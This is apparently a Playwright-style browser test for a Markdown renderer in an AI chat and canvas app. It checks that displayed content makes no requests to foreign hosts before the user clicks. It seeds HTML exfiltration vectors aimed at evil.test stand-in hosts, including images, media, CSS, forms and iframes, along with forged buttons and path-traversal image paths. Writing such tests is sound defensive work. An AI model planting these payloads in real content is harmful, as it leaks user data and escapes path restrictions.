// Rendered Markdown (agent text, canvas text, compare view) never talks to a foreign host by being shown:
// every request of the page is intercepted, and nothing may go out before the user clicks the app's own
// "Bild von … laden" button. Elements from the content that imitate that button do nothing.
import assert from 'node:assert/strict';
import { eventually, scenario, settle } from './harness.mjs';

const now = Date.now();
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
const PIXEL = 'https://img.evil.test/pixel.png';
const LINKED = 'https://linkedimg.evil.test/l.png';
const CHAT = 'Netz/Vektoren.chat';
const CANVAS = 'Netz/Vektoren.canvas';
const FOCUS = 'Netz/Vektoren.focus';

/** One host per vector, so a failure names the way out. `p` prefixes the hosts (chat, canvas). */
const vectors = (p) =>
  [
    `<img src="https://${p}rawimg.evil.test/a.png" alt="roh">`,
    `<img src="//${p}noscheme.evil.test/a.png" alt="ohne Schema">`,
    `<img srcset="https://${p}srcset.evil.test/a.png 1x" alt="satz">`,
    `<img src="/vault-raw/Netz/punkt.png" srcset="https://${p}srcset2.evil.test/a.png 2x" alt="vault mit srcset">`,
    `<picture><source srcset="https://${p}picture.evil.test/a.png"><img alt="p"></picture>`,
    `<video src="https://${p}video.evil.test/v.mp4" poster="https://${p}poster.evil.test/p.png" autoplay muted></video>`,
    `<video autoplay muted><source src="https://${p}source.evil.test/v.mp4"><track src="https://${p}track.evil.test/t.vtt" default></video>`,
    `<audio src="https://${p}audio.evil.test/a.mp3" autoplay></audio>`,
    `<svg width="10" height="10"><image href="https://${p}svg.evil.test/i.png" width="10" height="10"/></svg>`,
    `<table background="https://${p}background.evil.test/b.png"><tr><td background="https://${p}cell.evil.test/b.png">Zelle</td></tr></table>`,
    `<div style="background-image:url(https://${p}style.evil.test/s.png)">Stil</div>`,
    `<style>.md{background:url(https://${p}styletag.evil.test/s.png)}</style>`,
    `<input type="image" src="https://${p}inputimage.evil.test/i.png">`,
    `<form action="https://${p}form.evil.test/collect"><input name="q" value="geheim"><button type="submit">${p}Absenden</button></form>`,
    `<p><button formaction="https://${p}formaction.evil.test/collect">${p}Formaction</button></p>`,
    `<object data="https://${p}object.evil.test/o"></object>`,
    `<embed src="https://${p}embed.evil.test/e">`,
    `<iframe src="https://${p}iframe.evil.test/"></iframe>`,
    `<link rel="stylesheet" href="https://${p}link.evil.test/l.css">`,
    `<div class="md-img-blocked" data-src="https://${p}forged-div.evil.test/f.png">${p}Fälschung A</div>`,
    `<p><button type="button" class="md-img-load" data-src="https://${p}forged-button.evil.test/f.png">${p}Fälschung B</button></p>`,
    `<p><span class="md-img-load" data-src="https://${p}forged-span.evil.test/f.png">${p}Fälschung C</span></p>`,
    `<img src="/vault-raw/../api/markdown-probe-a" alt="Pfad A">`,
    `<img src="/vault-raw/%2e%2e/api/markdown-probe-b" alt="Pfad B">`,
    `<img src="/vault-raw/Netz/..%2f..%2fapi/markdown-probe-c" alt="Pfad C">`,
    `<img src="/vault-raw/Netz\\..\\..\\api\\markdown-probe-d" alt="Pfad D">`,
  ].join('\n\n');

const USUAL = [
  '## Übliches',
  '| A | B |\n|---|:-:|\n| 1 | 2 |',
  '```js\nconst antwort = 42;\n```',
  '- eins\n- [x] erledigt\n- [ ] offen',
  '> Ein Zitat',
  '[Ein Link](https://example.com/seite)',
  '<details><summary>Mehr dazu</summary>Verborgener Text</details>',
  '![Vault-Bild](/vault-raw/Netz/punkt.png)',
  `![Daten-Bild](data:image/png;base64,${PNG.toString('base64')})`,
].join('\n\n');

const TEXT = `${USUAL}\n\n![Fremdes Bild](${PIXEL} "Titel")\n\n[![Verlinktes Bild](${LINKED})](https://example.com/ziel)\n\n${vectors('')}\n`;

const chatFile = (id, text) => ({
  version: 1,
  id,
  provider: 'demo',
  permission: 'edits',
  createdAt: now,
  updatedAt: now,
  messages: [
    { id: 'u1', role: 'user', text: 'Zeig mir das.' },
    { id: 'a1', role: 'assistant', status: 'done', text, startedAt: now - 2000, endedAt: now },
  ],
});

const seed = async (app) => {
  await app.put('Netz/punkt.png', PNG);
  // a blob address of this page loads nothing from the network; it only has to survive as an image
  await app.put(CHAT, chatFile('netz1', `${TEXT}\n![Blob-Bild](blob:${app.baseUrl}/3f6c2f0e-0000-4000-8000-000000000000)\n`));
  await app.put('Netz/Zweiter.chat', chatFile('netz2', `Zweite Antwort\n\n${vectors('cmp-')}`));
  await app.put(CANVAS, { nodes: [{ id: 't1', type: 'text', text: `Canvas-Text\n\n${vectors('cv-')}`, x: 0, y: 0, width: 420, height: 600 }], edges: [] });
  await app.put(FOCUS, { version: 1, items: [CHAT, 'Netz/Zweiter.chat'], layout: 'tiles' });
};

await scenario('markdown', { seed }, async ({ app, browser, step }) => {
  const page = await browser.newPage({ viewport: { width: 1440, height: 900 } });
  const own = new URL(app.baseUrl).host;
  const foreign = [];
  const probes = [];
  const rawRequests = [];
  await page.route('**/*', (route) => {
    const url = route.request().url();
    const u = new URL(url);
    if (!/^https?:$/.test(u.protocol)) return route.continue();
    if (u.host !== own) {
      foreign.push(url);
      return url === PIXEL || url === LINKED ? route.fulfill({ contentType: 'image/png', body: PNG }) : route.abort();
    }
    if (u.pathname.includes('markdown-probe')) probes.push(url);
    if (u.pathname.startsWith('/vault-raw/')) rawRequests.push(u.pathname);
    return route.continue();
  });
  const open = (p) => page.goto(`${app.baseUrl}/?open=${encodeURIComponent(p)}`);
  /** Elements and attributes inside rendered Markdown that could load or send something by themselves. */
  const leftovers = (root) =>
    page.locator(root).evaluateAll((mds) =>
      mds.flatMap((md) => [
        ...[...md.querySelectorAll('video,audio,source,picture,track,svg,math,style,form,object,embed,iframe,link,meta,base,input:not([type=checkbox]),select,textarea')].map((e) => e.tagName.toLowerCase()),
        ...[...md.querySelectorAll('*')].flatMap((e) =>
          e
            .getAttributeNames()
            .filter((n) => ['srcset', 'poster', 'background', 'style', 'action', 'formaction', 'ping', 'data', 'srcdoc'].includes(n) || (n === 'src' && e.tagName !== 'IMG') || n.startsWith('on'))
            .map((n) => `${e.tagName.toLowerCase()}[${n}]`),
        ),
        // only the app's own image button may carry data-*; it is a <button>, which content cannot bring along
        ...[...md.querySelectorAll('*')].flatMap((e) => (e.tagName !== 'BUTTON' && e.getAttributeNames().some((n) => n.startsWith('data-')) ? [`${e.tagName.toLowerCase()}[data-*]`] : [])),
        ...[...md.querySelectorAll('img')].map((e) => e.getAttribute('src') ?? '').filter((s) => !s.startsWith('/vault-raw/Netz/punkt.png') && !s.startsWith('data:image/') && !s.startsWith('blob:')).map((s) => `img[src=${s}]`),
      ]),
    );
  const quiet = async (where) => {
    await settle(page);
    assert.deepEqual(foreign, [], `${where}: Anfrage an einen fremden Host ohne Klick`);
    assert.deepEqual(probes, [], `${where}: ein Bildpfad hat /vault-raw/ verlassen`);
  };

  step('Chat: Anzeigen fragt keinen fremden Host an');
  await open(CHAT);
  const md = page.locator('.md').filter({ hasText: 'Übliches' });
  await md.getByRole('button', { name: 'Bild von img.evil.test laden' }).waitFor();
  await md.getByText('Fälschung A').waitFor();
  await quiet('Chat');
  assert.deepEqual(await leftovers('.md'), [], 'selbst ladende oder sendende Reste im DOM');

  step('Chat: Übliches Markdown geht weiter');
  assert.equal(await md.locator('table td').first().innerText(), '1');
  assert.equal(await md.locator('th').nth(1).getAttribute('align'), 'center');
  assert.match(await md.locator('pre code.hljs').innerText(), /const antwort = 42;/);
  assert.ok((await md.locator('pre code.hljs span[class^="hljs-"]').count()) > 0, 'code is highlighted');
  await md.getByRole('button', { name: 'Kopieren' }).waitFor();
  assert.equal(await md.locator('li input[type=checkbox]').count(), 2);
  assert.deepEqual(await md.locator('li input[type=checkbox]').evaluateAll((els) => els.map((e) => [e.checked, e.disabled])), [[true, true], [false, true]]);
  assert.equal(await md.locator('blockquote').innerText(), 'Ein Zitat');
  const link = md.getByRole('link', { name: 'Ein Link' });
  assert.deepEqual([await link.getAttribute('href'), await link.getAttribute('target'), await link.getAttribute('rel')], ['https://example.com/seite', '_blank', 'noopener noreferrer']);
  assert.equal(await md.locator('details').evaluate((d) => d.open), false);
  await md.locator('summary').click();
  await md.getByText('Verborgener Text').waitFor();
  await eventually(async () => (await md.locator('img[alt="Vault-Bild"]').evaluate((i) => i.naturalWidth)) === 1, 5000, 'vault image loaded');
  await eventually(async () => (await md.locator('img[alt="Daten-Bild"]').evaluate((i) => i.naturalWidth)) === 1, 5000, 'data image loaded');
  assert.ok(rawRequests.every((p) => p === '/vault-raw/Netz/punkt.png'), `only the vault image was requested: ${rawRequests.join(', ')}`);

  step('Canvas-Text: Anzeigen fragt keinen fremden Host an');
  await open(CANVAS);
  await page.locator('.md').getByText('cv-Fälschung A').waitFor();
  await quiet('Canvas');
  assert.deepEqual(await leftovers('.md'), []);

  step('Fokus und Vergleich: Anzeigen fragt keinen fremden Host an');
  await open(FOCUS);
  await eventually(async () => (await page.locator('.focus-tile').count()) === 2, 8000, 'two tiles');
  await page.locator('.focus-tile .md').getByText('cmp-Fälschung A').waitFor();
  await page.locator('.focus-bar').getByRole('button', { name: 'Mehr' }).click();
  await page.getByRole('menuitem', { name: 'Letzte Antworten vergleichen' }).click();
  await page.locator('.compare-col .md').getByText('cmp-Fälschung A').waitFor();
  await quiet('Vergleich');
  assert.deepEqual(await leftovers('.md'), []);

  step('Gefälschte Auslöser und das Formular bewirken nichts');
  await open(CHAT);
  await md.getByText('Fälschung A').waitFor();
  for (const label of ['Fälschung A', 'Fälschung B', 'Fälschung C', 'Absenden', 'Formaction']) {
    await md.getByText(label, { exact: true }).click();
    await quiet(`Klick auf „${label}“`);
  }
  assert.equal(new URL(page.url()).host, own, 'the page stayed in the app');
  assert.deepEqual(await md.locator('img').evaluateAll((els) => els.map((e) => e.getAttribute('alt')).sort()), ['Blob-Bild', 'Daten-Bild', 'Vault-Bild', 'vault mit srcset']);

  step('Der eigene Knopf lädt genau dieses Bild');
  await md.getByRole('button', { name: 'Bild von img.evil.test laden' }).click();
  const img = md.locator(`img[src="${PIXEL}"]`);
  await img.waitFor();
  await eventually(async () => (await img.evaluate((i) => i.naturalWidth)) === 1, 5000, 'released image loaded');
  assert.equal(await img.getAttribute('alt'), 'Fremdes Bild');
  await settle(page);
  assert.deepEqual([...new Set(foreign)], [PIXEL], 'only the released image was requested');
  // the other foreign image is still a button, and nothing else changed
  await md.getByRole('button', { name: 'Bild von rawimg.evil.test laden' }).waitFor();
  assert.deepEqual(probes, []);

  step('Ein Bild in einem Link: der Knopf lädt das Bild und folgt dem Link nicht');
  const popups = [];
  page.context().on('page', (p) => popups.push(p.url()));
  await md.getByRole('button', { name: 'Bild von linkedimg.evil.test laden' }).click();
  await md.locator(`a[href="https://example.com/ziel"] img[src="${LINKED}"]`).waitFor();
  await settle(page);
  assert.deepEqual(popups, [], 'the link was not followed');
  assert.deepEqual([...new Set(foreign)], [PIXEL, LINKED]);
});
